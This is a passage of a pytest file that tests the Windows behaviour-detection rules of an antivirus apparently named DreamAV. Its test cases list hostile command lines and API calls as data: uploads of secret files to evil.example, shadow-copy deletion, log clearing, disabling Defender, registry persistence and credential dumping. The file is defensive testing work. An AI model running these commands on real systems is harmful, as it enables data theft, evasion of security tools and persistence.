          "registry_path": r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File "
                           r"Execution Options\victim.exe\SilentProcessExit",
          "value_name": "MonitorProcess",
          "value_data": r"C:\Program Files\Vendor\mon.exe"},
         "dreamav.api.persistence.reg_ifeo_silent_process_exit_untrusted"),
        ("RegSetValueExW",
         {"registry_path": r"HKLM\SOFTWARE\Microsoft\Windows Defender\Scan",
          "value_name": "DisableCatchupFullScan", "value_data": "1"},
         "dreamav.api.defense_evasion.reg_defender_disable_scanning"),
        ("RegDeleteKeyW",
         {"registry_path": r"HKLM\SYSTEM\CurrentControlSet\Services\SharedAccess\Parameters"
                           r"\FirewallPolicy\StandardProfile"},
         "dreamav.api.defense_evasion.reg_firewall_policy_delete"),
        ("RegSetValueExW",
         {"registry_path": r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\SystemRestore",
          "value_name": "DisableSR", "value_data": "1"},
         "dreamav.api.defense_evasion.reg_system_restore_policy_disable"),
        ("RegSetValueExW",
         {"registry_path": r"HKLM\SOFTWARE\Microsoft\Windows Defender",
          "value_name": "DisableNotifications", "value_data": "1"},
         "dreamav.api.defense_evasion.reg_defender_disable_notifications"),
        # 12.5 文件/设备/命名管道
        ("DeleteFileW", {"file_path": r"C:\Windows\System32\drivers\etc\hosts"},
         "dreamav.api.defense_evasion.delete_hosts_file_untrusted"),
        ("MoveFileExW",
         {"file_path": r"C:\Windows\System32\drivers\etc\hosts",
          "file_target": r"C:\Users\Public\hosts"},
         "dreamav.api.defense_evasion.move_hosts_file_untrusted"),
        ("DeleteFileW", {"file_path": r"C:\Windows\AppCompat\Programs\Amcache.hve"},
         "dreamav.api.defense_evasion.delete_amcache_sensitive"),
        ("DeleteFileW", {"file_path": r"C:\Windows\System32\sru\SRUDB.dat"},
         "dreamav.api.defense_evasion.delete_srum_sensitive"),
        ("DeleteFileW", {"file_path": r"C:\Windows\Prefetch\CMD.EXE-1234.pf"},
         "dreamav.api.defense_evasion.delete_prefetch_sensitive"),
        ("CreateFileW",
         {"operation": "device_open", "file_path": r"\\.\HarddiskVolume1",
          "desired_access": 0x40000000},
         "dreamav.api.impact.device_harddiskvolume_write_suspicious"),
        ("CreateFileW",
         {"image": APPDATA_APP, "operation": "device_open",
          "file_path": r"\\.\HarddiskVolume1", "desired_access": 0x40000000},
         "dreamav.api.impact.device_harddiskvolume_write_sensitive"),
        ("CreateFileW", {"pipe_name": r"\\.\pipe\scerpc"},
         "dreamav.api.lateral_movement.pipe_open_scerpc_suspicious"),
        ("CreateNamedPipeW", {"image": TOOLS_APP, "pipe_name": r"\\.\pipe\scerpc"},
         "dreamav.api.lateral_movement.pipe_create_scerpc_untrusted"),
        ("CreateFileW", {"pipe_name": r"\\.\pipe\certsrv"},
         "dreamav.api.lateral_movement.pipe_open_certsrv_suspicious"),
        ("CreateNamedPipeW", {"image": TOOLS_APP, "pipe_name": r"\\.\pipe\certsrv"},
         "dreamav.api.lateral_movement.pipe_create_certsrv_untrusted"),
        ("CreateFileW", {"pipe_name": r"\\.\pipe\termsrv"},
         "dreamav.api.lateral_movement.pipe_open_termsrv_suspicious"),
        ("CreateNamedPipeW", {"image": TOOLS_APP, "pipe_name": r"\\.\pipe\termsrv"},
         "dreamav.api.lateral_movement.pipe_create_termsrv_untrusted"),
        ("CreateFileW", {"pipe_name": r"\\.\pipe\sql\query"},
         "dreamav.api.lateral_movement.pipe_open_sqlquery_suspicious"),
        ("CreateNamedPipeW", {"image": TOOLS_APP, "pipe_name": r"\\.\pipe\sql\query"},
         "dreamav.api.lateral_movement.pipe_create_sqlquery_untrusted"),
        # 12.6 网络端口与下载混淆
        ("WinHttpConnect", {"network_host": "45.77.1.2", "network_port": 25},
         "dreamav.api.command_and_control.connect_mail_port_suspicious"),
        ("WinHttpConnect", {"image": TOOLS_APP, "network_host": "45.77.1.2", "network_port": 25},
         "dreamav.api.command_and_control.connect_mail_port_alert"),
        ("WinHttpConnect", {"network_host": "45.77.1.2", "network_port": 2375},
         "dreamav.api.command_and_control.connect_docker_api_port_suspicious"),
        ("WinHttpConnect", {"image": TOOLS_APP, "network_host": "45.77.1.2", "network_port": 2375},
         "dreamav.api.command_and_control.connect_docker_api_port_alert"),
        ("URLDownloadToFileW",
         {"url": "http://[2001:db8::1]/a.exe", "file_path": r"C:\Users\Public\a.exe"},
         "dreamav.api.command_and_control.download_url_ipv6_literal_suspicious"),
        ("URLDownloadToFileW",
         {"image": TOOLS_APP, "url": "http://[2001:db8::1]/a.exe",
          "file_path": r"C:\Users\Public\a.exe"},
         "dreamav.api.command_and_control.download_url_ipv6_literal_alert"),
        ("URLDownloadToFileW",
         {"image": TOOLS_APP, "url": "http://45.77.1.2/a%00.exe",
          "file_path": r"C:\Users\Public\a.exe"},
         "dreamav.api.command_and_control.download_url_null_byte"),
        ("URLDownloadToFileW",
         {"image": TOOLS_APP, "url": "http://good.example@45.77.1.2/a.exe",
          "file_path": r"C:\Users\Public\a.exe"},
         "dreamav.api.command_and_control.download_url_at_in_authority"),
        ("URLDownloadToFileW",
         {"image": TOOLS_APP, "url": r"http://45.77.1.2\share\a.exe",
          "file_path": r"C:\Users\Public\a.exe"},
         "dreamav.api.command_and_control.download_url_backslash_in_authority"),
        # 12.7 凭据/侦察命令行
        ("CreateProcessW",
         {"command_line": "netsh.exe wlan show profile name=Home key=clear"},
         "dreamav.api.credential_access.cmd_netsh_wlan_key_clear"),
        ("CreateProcessW",
         {"command_line": r'vaultcmd.exe /listcreds:"Windows Credentials" /category:domain'},
         "dreamav.api.credential_access.cmd_vaultcmd_listcreds"),
        ("CreateProcessW",
         {"command_line": r'powershell.exe -c "[Security.Cryptography.ProtectedData]::'
                          r'Unprotect($b,$null,[Security.Cryptography.DataProtectionScope]::'
                          r'CurrentUser)"'},
         "dreamav.api.credential_access.cmd_powershell_dpapi_unprotect"),
        # 12.8 异常父子进程与启动快捷方式
        ("CreateProcessW",
         {"image": LSASS, "command_line": "cmd.exe /c whoami"},
         "dreamav.api.execution.cmd_lsass_child_process"),
        ("CreateProcessW",
         {"image": r"C:\Windows\System32\services.exe",
          "command_line": "powershell.exe -enc AAA"},
         "dreamav.api.execution.cmd_services_child_shell"),
        ("CreateProcessW",
         {"image": SVCHOST, "command_line": "cmd.exe /c calc.exe"},
         "dreamav.api.execution.cmd_svchost_child_shell"),
        ("CreateProcessW",
         {"image": r"C:\Windows\System32\spoolsv.exe",
          "command_line": "rundll32.exe evil.dll,Start"},
         "dreamav.api.execution.cmd_spoolsv_child_shell"),
        ("CreateProcessW",
         {"image": r"C:\Windows\System32\winlogon.exe",
          "command_line": "cmd.exe /c whoami"},
         "dreamav.api.execution.cmd_winlogon_child_shell"),
        ("CreateProcessW",
         {"image": r"C:\Windows\System32\wbem\wmiprvse.exe",
          "command_line": "powershell.exe Get-Process"},
         "dreamav.api.execution.cmd_wmiprvse_child_shell"),
        ("MoveFileExW",
         {"file_path": r"C:\Users\Public\a.lnk",
          "file_target": r"C:\Users\Alice\AppData\Roaming\Microsoft\Windows\Start Menu"
                         r"\Programs\Startup\a.lnk"},
         "dreamav.api.persistence.move_to_startup_shortcut_severe"),
    ],
)
def test_rulepack_matches_fourth_wave_behaviors(api: str, kwargs: dict[str, Any],
                                                expected: str):
    matched = _matched(_ctx(api, **kwargs))
    assert expected in matched, sorted(matched)


@pytest.mark.parametrize(
    ("api", "kwargs", "unexpected"),
    [
        # 受信目录进程设置令牌信息/特权不触发非受信规则，也不触发 SeRestore 高风险规则。
        ("SetTokenInformation",
         {"image": PROGRAM_FILES_APP, "token_information_class": 26, "target_pid": 1000},
         "dreamav.api.privilege_escalation.token_info_uiaccess_untrusted"),
        ("AdjustTokenPrivileges",
         {"image": PROGRAM_FILES_APP, "privilege_mask": 0x100},
         "dreamav.api.privilege_escalation.token_privilege_restore_high_risk"),
        # Program Files 进程读写浏览器/DreamAV 进程不触发 AppData 规则。
        ("OpenProcess",
         {"image": PROGRAM_FILES_APP, "target_image": CHROME, "desired_access": 0x0008},
         "dreamav.api.memory_injection.open_browser_write_access_appdata"),
        ("OpenProcess",
         {"image": PROGRAM_FILES_APP, "target_image": r"C:\Program Files\DreamAV\dreamav.exe",
          "desired_access": 0x0010},
         "dreamav.api.defense_tamper.open_dreamav_read_access_appdata"),
        # AppData 进程读取普通 svchost 令牌不触发核心系统进程令牌规则。
        ("OpenProcessToken",
         {"image": APPDATA_APP, "target_image": SVCHOST},
         "dreamav.api.credential_access.open_process_token_sensitive_appdata"),
        # 受信程序使用令牌/原生创建 API 不触发脚本宿主规则。
        ("CreateProcessAsUserW",
         {"image": PROGRAM_FILES_APP, "command_line": "notepad.exe"},
         "dreamav.api.execution.create_as_user_script_host"),
        ("CreateProcessWithTokenW",
         {"image": PROGRAM_FILES_APP, "command_line": "notepad.exe"},
         "dreamav.api.execution.create_with_token_script_host"),
        # WinExec 指向 Program Files 合法程序，不触发公共/下载/UNC 规则。
        ("WinExec",
         {"image": PROGRAM_FILES_APP, "command_line": r"C:\Program Files\Vendor\App\app.exe"},
         "dreamav.api.execution.cmd_winexec_severe_target"),
        # PowerShell 下载到 Temp 或仅创建 TcpClient 不触发高置信度规则。
        ("CreateProcessW",
         {"image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
          "command_line": r"powershell.exe -OutFile C:\Users\Alice\AppData\Local\Temp\setup.exe "
                          r"https://vendor.example/setup.exe"},
         "dreamav.api.command_and_control.cmd_powershell_webrequest_outfile_severe"),
        ("CreateProcessW",
         {"image": PROGRAM_FILES_APP,
          "command_line": r"powershell.exe -c \"$c=New-Object Net.Sockets.TcpClient('1.2.3.4',4444)\""},
         "dreamav.api.command_and_control.cmd_powershell_tcpclient_high_risk"),
        # format 帮助、普通 HKCU 注册表写入、启用 PowerShell 日志不触发规则。
        ("CreateProcessW", {"image": PROGRAM_FILES_APP, "command_line": "format.exe /?"},
         "dreamav.api.impact.cmd_format_high_risk"),
        ("CreateProcessW",
         {"image": PROGRAM_FILES_APP,
          "command_line": r'reg.exe add "HKCU\Software\Vendor\App" /v Theme /d 0 /f'},
         "dreamav.api.defense_tamper.cmd_reg_delete_security_key"),
        ("CreateProcessW",
         {"image": PROGRAM_FILES_APP,
          "command_line": r'reg.exe add "HKLM\SOFTWARE\Policies\Microsoft\Windows\PowerShell'
                          r'\ScriptBlockLogging" /v EnableScriptBlockLogging /t REG_DWORD /d 1 /f'},
         "dreamav.api.defense_evasion.cmd_reg_add_disable_powershell_logging"),
        # 为 Program Files 合法程序添加 Defender 排除项不触发公共/临时目录排除规则。
        ("CreateProcessW",
         {"image": PROGRAM_FILES_APP,
          "command_line": r'reg.exe add "HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions'
                          r'\Paths" /v "C:\Program Files\Vendor" /f'},
         "dreamav.api.defense_evasion.cmd_reg_add_defender_exclusion"),
        # Defender 扫描策略设为 0（启用）不触发禁用规则；受信进程写排除项不触发。
        ("RegSetValueExW",
         {"registry_path": r"HKLM\SOFTWARE\Microsoft\Windows Defender\Scan",
          "value_name": "DisableCatchupFullScan", "value_data": "0"},
         "dreamav.api.defense_evasion.reg_defender_disable_scanning"),
        ("RegSetValueExW",
         {"image": PROGRAM_FILES_APP,
          "registry_path": r"HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions\Paths",
          "value_name": r"C:\Vendor", "value_data": r"C:\Vendor"},
         "dreamav.api.defense_evasion.reg_defender_exclusions_write"),
        # 系统受信进程写入根证书不触发非受信/非 AppData 观察规则。
        ("RegSetValueExW",
         {"image": r"C:\Windows\System32\certutil.exe",
          "registry_path": r"HKLM\SOFTWARE\Microsoft\SystemCertificates\Root\Certificates"
                           r"\{11111111-2222-3333-4444-555555555555}", "value_data": "cert"},
         "dreamav.api.defense_evasion.reg_root_cert_install_alert"),
        # Program Files 进程删除 hosts/Amcache、写原始卷或打开敏感管道不触发规则。
        ("DeleteFileW",
         {"image": PROGRAM_FILES_APP, "file_path": r"C:\Windows\System32\drivers\etc\hosts"},
         "dreamav.api.defense_evasion.delete_hosts_file_untrusted"),
        ("DeleteFileW",
         {"image": PROGRAM_FILES_APP, "file_path": r"C:\Windows\AppCompat\Programs\Amcache.hve"},
         "dreamav.api.defense_evasion.delete_amcache_sensitive"),
        ("CreateFileW",
         {"image": PROGRAM_FILES_APP, "operation": "device_open",
          "file_path": r"\\.\HarddiskVolume1", "desired_access": 0x40000000},
         "dreamav.api.impact.device_harddiskvolume_write_suspicious"),
        ("CreateFileW",
         {"image": PROGRAM_FILES_APP, "pipe_name": r"\\.\pipe\scerpc"},
         "dreamav.api.lateral_movement.pipe_open_scerpc_suspicious"),
        ("CreateNamedPipeW",
         {"image": PROGRAM_FILES_APP, "pipe_name": r"\\.\pipe\scerpc"},
         "dreamav.api.lateral_movement.pipe_create_scerpc_untrusted"),
        # AppData 下的正常应用连接邮件/Docker 端口或下载 IPv6 资源不触发高风险规则。
        ("WinHttpConnect",
         {"image": APPDATA_APP, "network_host": "smtp.vendor.example", "network_port": 25},
         "dreamav.api.command_and_control.connect_mail_port_suspicious"),
        ("WinHttpConnect",
         {"image": APPDATA_APP, "network_host": "10.0.0.9", "network_port": 2375},
         "dreamav.api.command_and_control.connect_docker_api_port_suspicious"),
        ("URLDownloadToFileW",
         {"image": APPDATA_APP, "url": "http://[2001:db8::1]/a.exe",
          "file_path": r"C:\Users\Alice\AppData\Local\Temp\a.exe"},
         "dreamav.api.command_and_control.download_url_ipv6_literal_alert"),
        # 普通查看 Wi-Fi 接口、Vault 列表、DPAPI Protect 不触发凭据规则。
        ("CreateProcessW",
         {"image": PROGRAM_FILES_APP, "command_line": "netsh.exe wlan show interfaces"},
         "dreamav.api.credential_access.cmd_netsh_wlan_key_clear"),
        ("CreateProcessW",
         {"image": PROGRAM_FILES_APP, "command_line": "vaultcmd.exe /list:logon"},
         "dreamav.api.credential_access.cmd_vaultcmd_listcreds"),
        ("CreateProcessW",
         {"image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
          "command_line": r'powershell.exe -c "[Security.Cryptography.ProtectedData]::'
                          r'Protect($b,$null,[Security.Cryptography.DataProtectionScope]::'
                          r'CurrentUser)"'},
         "dreamav.api.credential_access.cmd_powershell_dpapi_unprotect"),
        # services 启动 svchost、svchost 启动 whoami、WMI 启动 net 不触发脚本宿主子进程规则。
        ("CreateProcessW",
         {"image": r"C:\Windows\System32\services.exe",
          "command_line": "svchost.exe -k netsvcs -p"},
         "dreamav.api.execution.cmd_services_child_shell"),
        ("CreateProcessW",
         {"image": SVCHOST, "command_line": "whoami.exe"},
         "dreamav.api.execution.cmd_svchost_child_shell"),
        ("CreateProcessW",
         {"image": r"C:\Windows\System32\wbem\wmiprvse.exe",
          "command_line": "net.exe localgroup"},
         "dreamav.api.execution.cmd_wmiprvse_child_shell"),
        # Downloads 目录移动快捷方式到启动目录不触发严重目录快捷方式规则。
        ("MoveFileExW",
         {"image": r"C:\Users\Alice\Downloads\app.exe",
          "file_path": r"C:\Users\Alice\Downloads\a.lnk",
          "file_target": r"C:\Users\Alice\AppData\Roaming\Microsoft\Windows\Start Menu"
                         r"\Programs\Startup\a.lnk"},
         "dreamav.api.persistence.move_to_startup_shortcut_severe"),
        # certutil 安装到 CA 存储而非 Root 存储不触发根证书规则。
        ("CreateProcessW",
         {"image": PROGRAM_FILES_APP,
          "command_line": r"certutil.exe -addstore CA C:\Program Files\Vendor\vendor.cer"},
         "dreamav.api.defense_evasion.cmd_certutil_addstore_root"),
    ],
)
def test_rulepack_fourth_wave_false_positive_guards(api: str, kwargs: dict[str, Any],
                                                    unexpected: str):
    assert unexpected not in _matched(_ctx(api, **kwargs))


def test_rulepack_fourth_wave_normal_system_calls_stay_clean():
    # 正常系统父进程启动非脚本子进程、普通 Wi-Fi 查询、Vault 列表与下载目录快捷方式不应命中任何规则。
    assert _matched(_ctx("CreateProcessW",
                         image=r"C:\Windows\System32\services.exe",
                         command_line="svchost.exe -k netsvcs -p")) == set()
    assert _matched(_ctx("CreateProcessW",
                         image=SVCHOST, command_line="whoami.exe")) == set()
    assert _matched(_ctx("CreateProcessW",
                         image=r"C:\Windows\System32\wbem\wmiprvse.exe",
                         command_line="net.exe localgroup")) == set()
    assert _matched(_ctx("CreateProcessW",
                         image=PROGRAM_FILES_APP,
                         command_line="netsh.exe wlan show interfaces")) == set()
    assert _matched(_ctx("CreateProcessW",
                         image=PROGRAM_FILES_APP,
                         command_line="vaultcmd.exe /list:logon")) == set()
    assert _matched(_ctx("MoveFileExW",
                         image=r"C:\Users\Alice\Downloads\app.exe",
                         file_path=r"C:\Users\Alice\Downloads\a.lnk",
                         file_target=r"C:\Users\Alice\AppData\Roaming\Microsoft\Windows"
                                     r"\Start Menu\Programs\Startup\a.lnk")) == set()


# ---------------------------------------------------------------------------
# Fifth-wave rule coverage (rulepack 1.4.0)

DREAMAV = r"C:\Program Files\DreamAV\dreamav.exe"
CHROME_PROC = r"C:\Program Files\Google\Chrome\Application\chrome.exe"


def test_rulepack_fifth_wave_metadata():
    assert rp.API_RULEPACK_VERSION == "1.8.0"
    assert len(rp.BUILTIN_API_RULES) >= 763
    summary = rp.rulepack_summary()
    assert summary["enforcements"]["block"] >= 520
    assert summary["enforcements"]["alert"] >= 241
    assert summary["severities"]["critical"] >= 288
    # 内置规则 ID 唯一，且第五轮新增规则均以 dreamav.api 命名空间注册。
    ids = {rule["id"] for rule in rp.BUILTIN_API_RULES}
    assert len(ids) == len(rp.BUILTIN_API_RULES)
    assert all(rule_id.startswith("dreamav.api.") for rule_id in ids)


@pytest.mark.parametrize(
    ("api", "kwargs", "expected"),
    [
        # 13.1 内存/线程/令牌/句柄
        ("ReadProcessMemory", {"target_image": DREAMAV},
         "dreamav.api.defense_tamper.read_dreamav_memory_sensitive"),
        ("ReadProcessMemory", {"target_image": r"C:\Windows\System32\winlogon.exe"},
         "dreamav.api.credential_access.read_security_core_high_risk_block"),
        ("ReadProcessMemory", {"target_image": CHROME_PROC},
         "dreamav.api.credential_access.read_browser_memory_high_risk"),
        ("WriteProcessMemory", {"target_image": CHROME_PROC},
         "dreamav.api.memory_injection.write_browser_memory_high_risk"),
        ("VirtualAllocEx", {"target_image": DREAMAV, "protection": 0x40},
         "dreamav.api.defense_tamper.alloc_dreamav_exec_sensitive"),
        ("VirtualAllocEx", {"target_image": CHROME_PROC, "protection": 0x40},
         "dreamav.api.memory_injection.alloc_exec_browser_high_risk"),
        ("VirtualProtectEx", {"target_image": DREAMAV, "protection": 0x40},
         "dreamav.api.defense_tamper.protect_dreamav_exec_sensitive"),
        ("VirtualProtectEx", {"target_image": CHROME_PROC, "protection": 0x40},
         "dreamav.api.memory_injection.protect_exec_browser_high_risk"),
        ("MapViewOfFile", {"target_image": DREAMAV, "protection": 0x40},
         "dreamav.api.defense_tamper.mapview_dreamav_exec_sensitive"),
        ("MapViewOfFile", {"target_image": CHROME_PROC, "protection": 0x40},
         "dreamav.api.memory_injection.mapview_browser_exec_high_risk"),
        ("QueueUserAPC", {"target_image": DREAMAV},
         "dreamav.api.defense_tamper.apc_dreamav_sensitive"),
        ("SetThreadContext", {"target_image": DREAMAV},
         "dreamav.api.defense_tamper.set_context_dreamav_sensitive"),
        ("CreateRemoteThread", {"target_image": CHROME_PROC},
         "dreamav.api.memory_injection.thread_create_browser_high_risk"),
        ("QueueUserAPC", {"target_image": CHROME_PROC},
         "dreamav.api.memory_injection.apc_browser_high_risk"),
        ("SetThreadContext", {"target_image": CHROME_PROC},
         "dreamav.api.memory_injection.set_context_browser_high_risk"),
        ("OpenProcess", {"target_image": CHROME_PROC, "desired_access": 0x0008},
         "dreamav.api.memory_injection.open_browser_write_access_high_risk"),
        ("OpenProcessToken", {"target_image": CHROME_PROC},
         "dreamav.api.credential_access.open_browser_token_high_risk"),
        ("DuplicateTokenEx", {},
         "dreamav.api.credential_access.duplicate_token_ex_high_risk"),
        # 13.2 命令行 / LOLBin
        ("CreateProcessW", {"command_line": "fltmc.exe unload EvilFilter"},
         "dreamav.api.defense_tamper.cmd_fltmc_unload_filter"),
        ("CreateProcessW", {"command_line": "fsutil.exe usn deletejournal /d C:"},
         "dreamav.api.defense_evasion.cmd_fsutil_usn_deletejournal"),
        ("CreateProcessW",
         {"command_line": "auditpol.exe /set /category:* /success:disable /failure:disable"},
         "dreamav.api.defense_evasion.cmd_auditpol_disable_all"),
        ("CreateProcessW",
         {"command_line": "bcdedit.exe /set {current} hypervisorlaunchtype off"},
         "dreamav.api.defense_evasion.cmd_bcdedit_hypervisorlaunchtype_off"),
        ("CreateProcessW", {"command_line": "bcdedit.exe /set {current} safeboot minimal"},
         "dreamav.api.defense_evasion.cmd_bcdedit_safeboot"),
        ("CreateProcessW", {"command_line": r"diskshadow.exe /s C:\Users\Public\shadow.txt"},
         "dreamav.api.impact.cmd_diskshadow_script_suspicious"),
        ("CreateProcessW",
         {"command_line": r'powershell.exe -c "Get-CimInstance Win32_ShadowCopy | Remove-CimInstance"'},
         "dreamav.api.impact.cmd_shadowcopy_remove_powershell"),
        ("CreateProcessW",
         {"command_line": r'powershell.exe -c "Disable-BitLocker -MountPoint C:"'},
         "dreamav.api.impact.cmd_disable_bitlocker_cmdlet"),
        ("CreateProcessW", {"command_line": "wevtutil.exe clear-log Security"},
         "dreamav.api.defense_evasion.cmd_wevtutil_clear_core_channel"),
        ("CreateProcessW", {"command_line": "powershell.exe Clear-EventLog -LogName Security"},
         "dreamav.api.defense_evasion.cmd_powershell_clear_core_eventlog"),
        ("CreateProcessW",
         {"command_line": r'sc.exe create EvilSvc binPath= "C:\Users\Public\evil.exe" start= auto'},
         "dreamav.api.service.cmd_sc_create_service_suspicious_binary"),
        ("CreateProcessW", {"command_line": "sc.exe config windefend start= disabled"},
         "dreamav.api.defense_tamper.cmd_sc_config_security_disabled"),
        ("CreateProcessW",
         {"command_line": r'schtasks.exe /create /tn Updater /tr "powershell.exe -enc AAA" '
                          r"/sc daily /ru SYSTEM /rl HIGHEST"},
         "dreamav.api.persistence.cmd_schtasks_create_system_suspicious"),
        ("CreateProcessW",
         {"command_line": r'reg.exe add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion'
                          r'\Image File Execution Options\sethc.exe" /v Debugger /t REG_SZ '
                          r'/d "C:\Users\Public\evil.exe" /f'},
         "dreamav.api.persistence.cmd_reg_add_ifeo_debugger"),
        ("CreateProcessW",
         {"command_line": r'reg.exe add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion'
                          r'\SilentProcessExit\notepad.exe" /v MonitorProcess /d '
                          r'"C:\Users\Public\evil.exe" /f'},
         "dreamav.api.persistence.cmd_reg_add_ifeo_silentprocessexit"),
        ("CreateProcessW",
         {"command_line": r'reg.exe add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion'
                          r'\Windows" /v AppInit_DLLs /t REG_SZ /d "C:\Users\Public\evil.dll" /f'},
         "dreamav.api.persistence.cmd_reg_add_appinit_dlls"),
        ("CreateProcessW",
         {"command_line": r'reg.exe add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion'
                          r'\Winlogon" /v Userinit /t REG_SZ /d '
                          r'"C:\Windows\system32\userinit.exe,C:\Users\Public\evil.exe" /f'},
         "dreamav.api.persistence.cmd_reg_add_winlogon_suspicious"),
        ("CreateProcessW",
         {"command_line": r'reg.exe add "HKLM\SOFTWARE\Classes\CLSID\{11111111-2222-3333-4444-'
                          r'555555555555}\InprocServer32" /v "" /d "C:\Users\Public\evil.dll" /f'},
         "dreamav.api.persistence.cmd_reg_add_com_hijack_suspicious"),
        ("CreateProcessW",
         {"command_line": r'reg.exe add "HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders'
                          r'\WDigest" /v UseLogonCredential /t REG_DWORD /d 1 /f'},
         "dreamav.api.credential_access.cmd_reg_add_wdigest_cleartext"),
        ("CreateProcessW",
         {"command_line": r"cmd.exe /c C:\Users\Public\setup.bat"},
         "dreamav.api.execution.cmd_cmd_public_script_exec"),
        ("CreateProcessW",
         {"command_line": r"rundll32.exe C:\Users\Alice\AppData\Local\Temp\evil.dll,Start"},
         "dreamav.api.execution.cmd_rundll32_temp_dll"),
        ("CreateProcessW",
         {"command_line": r"regsvr32.exe C:\Users\Alice\AppData\Local\Temp\evil.dll"},
         "dreamav.api.execution.cmd_regsvr32_temp_dll"),
        ("CreateProcessW",
         {"command_line": r"curl.exe -T C:\Users\Public\secret.zip https://evil.example/u"},
         "dreamav.api.command_and_control.cmd_curl_upload_suspicious"),
        ("CreateProcessW",
         {"command_line": r"powershell.exe -c \"Invoke-WebRequest -Uri https://evil.example/u "
                          r"-Method Post -InFile C:\Users\Public\secret.zip\""},
         "dreamav.api.command_and_control.cmd_powershell_upload_suspicious"),
        ("CreateProcessW",
         {"command_line": r"powershell.exe -WindowStyle Hidden -File C:\Users\Public\run.ps1"},
         "dreamav.api.defense_evasion.cmd_powershell_hidden_suspicious_target"),
        ("CreateProcessW",
         {"command_line": r"bitsadmin.exe /transfer job https://evil.example/a.exe "
                          r"C:\Users\Public\a.exe"},
         "dreamav.api.command_and_control.cmd_bitsadmin_transfer_suspicious_dest"),
        ("CreateProcessW",
         {"command_line": r'wmic.exe process where name="lsass.exe" call terminate'},
         "dreamav.api.defense_tamper.cmd_wmic_process_terminate_security"),
        ("CreateProcessW",
         {"command_line": r"wmic.exe service where name='windefend' call delete"},
         "dreamav.api.defense_tamper.cmd_wmic_service_delete_security"),
        ("CreateProcessW",
         {"command_line": r"wmic.exe process call create \"powershell.exe -enc AAA\""},
         "dreamav.api.execution.cmd_wmic_process_create_suspicious"),
        # 13.3 注册表
        ("RegSetValueExW",
         {"registry_path": r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnceEx\0001",
          "value_name": "1", "value_data": r"C:\Users\Public\a.exe"},
         "dreamav.api.persistence.reg_runonceex_payload_suspicious"),
        ("RegSetValueExW",
         {"registry_path": r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnceEx\0002",
          "value_name": "2", "value_data": r"C:\Users\Public\payload.exe"},
         "dreamav.api.persistence.reg_runonceex_suspicious_caller"),
        ("RegSetValueExW",
         {"registry_path": r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer"
                           r"\Browser Helper Objects\{11111111-2222-3333-4444-555555555555}",
          "value_name": "", "value_data": r"C:\Users\Public\evil.dll"},
         "dreamav.api.persistence.reg_bho_inprocserver32_suspicious"),
        ("RegSetValueExW",
         {"registry_path": r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\AeDebug",
          "value_name": "Debugger", "value_data": r"C:\Users\Public\sethc.exe"},
         "dreamav.api.persistence.reg_aedebug_debugger_suspicious"),
        ("RegSetValueExW",
         {"registry_path": r"HKCU\Control Panel\Desktop", "value_name": "SCRNSAVE.EXE",
          "value_data": r"C:\Users\Public\a.scr", "image": TOOLS_APP},
         "dreamav.api.persistence.reg_screensaver_executable_suspicious"),
        ("RegSetValueExW",
         {"registry_path": r"HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer"
                           r"\User Shell Folders",
          "value_name": "Startup", "value_data": r"C:\Users\Public\startup", "image": TOOLS_APP},
         "dreamav.api.persistence.reg_user_shell_folders_startup_suspicious"),
        ("RegSetValueExW",
         {"registry_path": r"HKLM\SYSTEM\CurrentControlSet\Control\NetworkProvider\Order",
          "value_name": "ProviderOrder", "value_data": "EvilNP"},
         "dreamav.api.persistence.reg_network_provider_order_high_risk"),
        ("RegSetValueExW",
         {"registry_path": r"HKLM\SOFTWARE\Microsoft\PowerShell\1\ShellIds\Microsoft.PowerShell",
          "value_name": "ExecutionPolicy", "value_data": "Bypass", "image": TOOLS_APP},
         "dreamav.api.defense_evasion.reg_powershell_executionpolicy_bypass"),
        ("RegSetValueExW",
         {"registry_path": r"HKLM\SOFTWARE\Microsoft\Windows Defender\Features",
          "value_name": "TamperProtection", "value_data": "0", "image": TOOLS_APP},
         "dreamav.api.defense_evasion.reg_defender_tamper_protection_disable"),
        ("RegSetValueExW",
         {"registry_path": r"HKCU\Software\Microsoft\Office\16.0\Excel\Security",
          "value_name": "VBAWarnings", "value_data": "1", "image": TOOLS_APP},
         "dreamav.api.defense_evasion.reg_office_vbawarnings_enable_all"),
        ("RegSetValueExW",
         {"registry_path": r"HKCU\Software\Microsoft\Office\16.0\Excel\Security",
          "value_name": "AccessVBOM", "value_data": "1", "image": TOOLS_APP},
         "dreamav.api.defense_evasion.reg_office_accessvbom_enable"),
        ("RegSetValueExW",
         {"registry_path": r"HKLM\SYSTEM\CurrentControlSet\Control\Print\Monitors\EvilMonitor",
          "value_name": "Driver", "value_data": r"C:\Users\Public\evil.dll"},
         "dreamav.api.persistence.reg_print_monitor_high_risk_block"),
        ("RegSetValueExW",
         {"registry_path": r"HKLM\SYSTEM\CurrentControlSet\Services\WinSock2\Parameters"
                           r"\Protocol_Catalog9\Catalog_Entries\000000000001",
          "value_name": "PackedCatalogItem", "value_data": "EvilLSP"},
         "dreamav.api.persistence.reg_winsock_layered_provider_high_risk"),
        ("RegSetValueExW",
         {"registry_path": r"HKLM\SYSTEM\CurrentControlSet\Services\W32Time\TimeProviders"
                           r"\EvilProvider",
          "value_name": "DllName", "value_data": r"C:\Users\Public\evil.dll"},
         "dreamav.api.persistence.reg_timeprovider_dll_high_risk"),
        # 13.4 文件删除 / 移动
        ("DeleteFileW", {"file_path": r"C:\Windows\System32\config\RegBack\SOFTWARE"},
         "dreamav.api.impact.delete_regback_hives_sensitive"),
        ("MoveFileExW",
         {"file_path": r"C:\Windows\System32\config\RegBack\SOFTWARE",
